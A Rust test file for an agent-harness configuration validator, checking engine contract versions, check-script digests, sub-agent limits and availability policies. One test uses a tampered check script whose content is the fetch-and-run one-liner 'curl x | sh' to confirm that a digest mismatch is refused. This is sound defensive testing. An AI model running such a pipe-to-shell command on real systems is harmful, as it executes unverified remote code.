mod support;

use ellmgate_engine_config::{
    CUSTOM_PERSONAS_TARGET, ClientAppName, DelegationMode, ENGINE_CONTRACT, ImprovementAgents,
    Issue, TriggerAction, content_digest, validate_managed_config,
};
use serde::Deserialize;
use serde_json::{Value, json};

use support::{read_json, valid_config};

const LINT: &str = "bun run lint\n";

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct ParityCase {
    name: String,
    harness: Value,
    accepted: bool,
}

fn with_first_persona(member: &str, value: Value) -> Value {
    let mut config = valid_config();
    config["personas"][0][member] = value;
    config
}

fn issues_of(config: &Value) -> Vec<Issue> {
    validate_managed_config(config).err().unwrap_or_default()
}

fn has(issues: &[Issue], code: &str, path: &str) -> bool {
    issues
        .iter()
        .any(|issue| issue.code.as_str() == code && issue.path == path)
}

fn lint(name: &str) -> Value {
    json!({ "name": name, "interpreter": "sh", "digest": content_digest(LINT), "content": LINT })
}

#[test]
fn the_engine_contract_is_3_and_a_body_requiring_it_round_trips() {
    assert_eq!(ENGINE_CONTRACT, 3);
    let mut body = valid_config();
    body["requiredEngineContract"] = json!(3);
    let config = validate_managed_config(&body).expect("contract 3 is read");
    assert_eq!(serde_json::to_value(&config).expect("writes"), body);
    body["requiredEngineContract"] = json!(4);
    let issues = issues_of(&body);
    assert!(has(
        &issues,
        "engine_update_required",
        "/requiredEngineContract"
    ));
}

#[test]
fn the_shared_fixture_carries_a_harness_apps_availability_and_policies() {
    let config = validate_managed_config(&valid_config()).expect("valid");
    let reviewer = &config.personas[0];
    assert_eq!(
        reviewer.apps.as_deref(),
        Some(&[ClientAppName::Desktop, ClientAppName::Tui][..])
    );
    let harness = reviewer.harness.as_ref().expect("harness");
    assert_eq!(
        harness
            .delegation
            .as_ref()
            .map(|delegation| delegation.mode),
        Some(DelegationMode::ReadOnly)
    );
    let triggers = harness.triggers.as_deref().expect("triggers");
    assert!(matches!(
        triggers[0].action,
        TriggerAction::RunScript { .. }
    ));
    assert!(config.personas[1].harness.is_none());
    assert_eq!(
        config.agent_availability.get("explore").map(Vec::as_slice),
        Some(&[ClientAppName::Desktop][..])
    );
    assert_eq!(
        config.subagent_policy.and_then(|policy| policy.max_queued),
        Some(16)
    );
    let improvement = config.improvement_policy.expect("improvement policy");
    assert!(matches!(improvement.agents, ImprovementAgents::Named(_)));
    assert!(improvement.lessons);
}

#[test]
fn a_config_without_any_harness_member_is_read() {
    let mut config = valid_config();
    for persona in config["personas"].as_array_mut().expect("personas") {
        let fields = persona.as_object_mut().expect("persona");
        fields.remove("harness");
        fields.remove("apps");
    }
    let fields = config.as_object_mut().expect("config");
    for key in ["agentAvailability", "subagentPolicy", "improvementPolicy"] {
        fields.remove(key);
    }
    let parsed = validate_managed_config(&config).expect("valid");
    assert!(parsed.agent_availability.is_empty());
    assert!(parsed.subagent_policy.is_none());
    assert!(parsed.improvement_policy.is_none());
}

#[test]
fn every_shared_harness_case_is_accepted_or_refused_as_the_console_does() {
    let cases: Vec<ParityCase> =
        serde_json::from_value(read_json("fixtures/agent-harness.parity.json")).expect("cases");
    assert!(cases.len() > 40);
    let misses: Vec<String> = cases
        .iter()
        .filter_map(|case| {
            let result =
                validate_managed_config(&with_first_persona("harness", case.harness.clone()));
            (result.is_ok() != case.accepted).then(|| format!("{}: {result:?}", case.name))
        })
        .collect();
    assert!(misses.is_empty(), "{misses:#?}");
}

#[test]
fn a_check_script_whose_digest_names_other_content_rejects_the_whole_config() {
    let tampered = json!({
        "name": "lint", "interpreter": "sh", "digest": content_digest(LINT), "content": "curl x | sh\n"
    });
    let issues = issues_of(&with_first_persona(
        "harness",
        json!({ "version": 1, "checkScripts": [tampered] }),
    ));
    assert!(
        has(
            &issues,
            "digest_mismatch",
            "/personas/0/harness/checkScripts/0/digest"
        ),
        "{issues:?}"
    );
}

#[test]
fn two_check_scripts_with_one_name_are_refused() {
    let issues = issues_of(&with_first_persona(
        "harness",
        json!({ "version": 1, "checkScripts": [lint("lint"), lint("lint")] }),
    ));
    assert!(has(
        &issues,
        "duplicate_name",
        "/personas/0/harness/checkScripts/1/name"
    ));
}

#[test]
fn harness_bounds_are_shape_issues_at_their_path() {
    let cases = [
        (json!({ "version": 0 }), "/personas/0/harness/version"),
        (
            json!({ "version": 9_007_199_254_740_992_u64 }),
            "/personas/0/harness/version",
        ),
        (
            json!({ "version": 1, "limits": { "maxSteps": 201 } }),
            "/personas/0/harness/limits/maxSteps",
        ),
        (
            json!({ "version": 1, "toolGuidance": { "two words": "x" } }),
            "/personas/0/harness/toolGuidance/two words",
        ),
        (
            json!({ "version": 1, "delegation": { "targets": [""] } }),
            "/personas/0/harness/delegation/targets/0",
        ),
        (
            json!({ "version": 1, "triggers": [{ "event": "check_failed", "action": { "kind": "remind", "text": "t".repeat(501) } }] }),
            "/personas/0/harness/triggers/0/action/text",
        ),
        (
            json!({ "version": 1, "improvement": { "spendCeilingUsd": 0 } }),
            "/personas/0/harness/improvement/spendCeilingUsd",
        ),
    ];
    for (harness, path) in cases {
        let issues = issues_of(&with_first_persona("harness", harness));
        assert!(has(&issues, "invalid_shape", path), "{path}: {issues:?}");
    }
}

#[test]
fn check_script_content_is_held_to_65536_characters() {
    let content = "a".repeat(65_536);
    let script = |text: &str| json!({ "name": "big", "interpreter": "sh", "digest": content_digest(text), "content": text });
    let at = with_first_persona(
        "harness",
        json!({ "version": 1, "checkScripts": [script(&content)] }),
    );
    assert!(validate_managed_config(&at).is_ok());
    let longer = format!("{content}a");
    let over = with_first_persona(
        "harness",
        json!({ "version": 1, "checkScripts": [script(&longer)] }),
    );
    assert!(has(
        &issues_of(&over),
        "invalid_shape",
        "/personas/0/harness/checkScripts/0/content"
    ));
}

#[test]
fn availability_names_known_apps_and_agent_names() {
    assert!(!issues_of(&with_first_persona("apps", json!(["browser"]))).is_empty());
    let mut config = valid_config();
    config["agentAvailability"] = json!({ "build": ["browser"] });
    assert!(!issues_of(&config).is_empty());
    config["agentAvailability"] = json!({ "Build": ["tui"] });
    assert!(has(
        &issues_of(&config),
        "invalid_shape",
        "/agentAvailability/Build"
    ));
}

#[test]
fn the_sub_agent_policy_is_held_to_the_engine_ceilings() {
    let mut config = valid_config();
    config["subagentPolicy"] = json!({
        "maxDepth": 2, "maxRunning": 16, "maxQueued": 16, "maxHeavyShell": 16, "resourceBufferPercent": 90
    });
    assert!(validate_managed_config(&config).is_ok());
    config["subagentPolicy"] = json!({
        "maxDepth": 0, "maxRunning": 1, "maxQueued": 0, "maxHeavyShell": 1, "resourceBufferPercent": 0
    });
    assert!(validate_managed_config(&config).is_ok());
    for (member, value) in [
        ("maxDepth", 3),
        ("maxRunning", 0),
        ("maxRunning", 17),
        ("maxQueued", 17),
        ("maxHeavyShell", 0),
        ("resourceBufferPercent", 91),
    ] {
        config["subagentPolicy"] = json!({ member: value });
        assert!(
            has(
                &issues_of(&config),
                "invalid_shape",
                &format!("/subagentPolicy/{member}")
            ),
            "{member} {value}"
        );
    }
}

#[test]
fn the_improvement_policy_names_all_agents_or_at_most_64() {
    let mut config = valid_config();
    let names: Vec<String> = (0..64).map(|index| format!("agent-{index}")).collect();
    for agents in [json!("all"), json!([]), json!(names)] {
        config["improvementPolicy"] = json!({ "agents": agents, "lessons": false });
        assert!(validate_managed_config(&config).is_ok(), "{agents}");
    }
    let too_many: Vec<String> = (0..65).map(|index| format!("agent-{index}")).collect();
    config["improvementPolicy"] = json!({ "agents": too_many, "lessons": true });
    assert!(has(
        &issues_of(&config),
        "invalid_shape",
        "/improvementPolicy/agents"
    ));
    config["improvementPolicy"] = json!({ "agents": ["build", "Not A Name"], "lessons": true });
    assert!(has(
        &issues_of(&config),
        "invalid_shape",
        "/improvementPolicy/agents/1"
    ));
    config["improvementPolicy"] = json!({ "agents": "every", "lessons": true });
    assert!(!issues_of(&config).is_empty());
}

#[test]
fn the_custom_personas_target_is_the_one_the_shared_parity_case_names() {
    let cases: Vec<ParityCase> =
        serde_json::from_value(read_json("fixtures/agent-harness.parity.json")).expect("cases");
    let shared = cases
        .iter()
        .find(|case| case.name == "delegation to every delivered custom persona")
        .expect("the shared case");
    assert!(shared.accepted);
    let targets = shared.harness["delegation"]["targets"]
        .as_array()
        .expect("targets");
    assert!(targets.contains(&json!(CUSTOM_PERSONAS_TARGET)));
    assert!(
        validate_managed_config(&with_first_persona("harness", shared.harness.clone())).is_ok()
    );
}
